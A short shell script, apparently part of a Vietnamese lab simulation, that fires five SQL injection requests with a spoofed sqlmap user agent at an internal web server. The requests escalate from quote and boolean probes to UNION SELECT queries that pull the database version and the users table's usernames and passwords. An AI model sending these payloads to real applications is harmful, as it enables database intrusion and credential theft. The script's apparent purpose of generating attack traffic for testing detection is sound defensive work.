#!/bin/sh
# KỊCH BẢN 3 — Tấn công SQL Injection vào web nội bộ (chạy trên mophong-attacker)
W=http://10.66.0.10; SRC=${SRC:-10.66.0.200}
curl -s -o /dev/null --interface $SRC -A "sqlmap/1.8#stable (https://sqlmap.org)" "$W/products?id=7"
curl -s -o /dev/null --interface $SRC -A "sqlmap/1.8#stable (https://sqlmap.org)" "$W/products?id=7%27"
curl -s -o /dev/null --interface $SRC -A "sqlmap/1.8#stable (https://sqlmap.org)" "$W/products?id=7%20AND%201=1"
curl -s -o /dev/null --interface $SRC -A "sqlmap/1.8#stable (https://sqlmap.org)" "$W/products?id=7%20UNION%20SELECT%20null,version()--"
curl -s -o /dev/null --interface $SRC -A "sqlmap/1.8#stable (https://sqlmap.org)" "$W/products?id=7%20UNION%20SELECT%20username,password%20FROM%20users--"
echo "[+] Đã gửi 5 request SQLi"
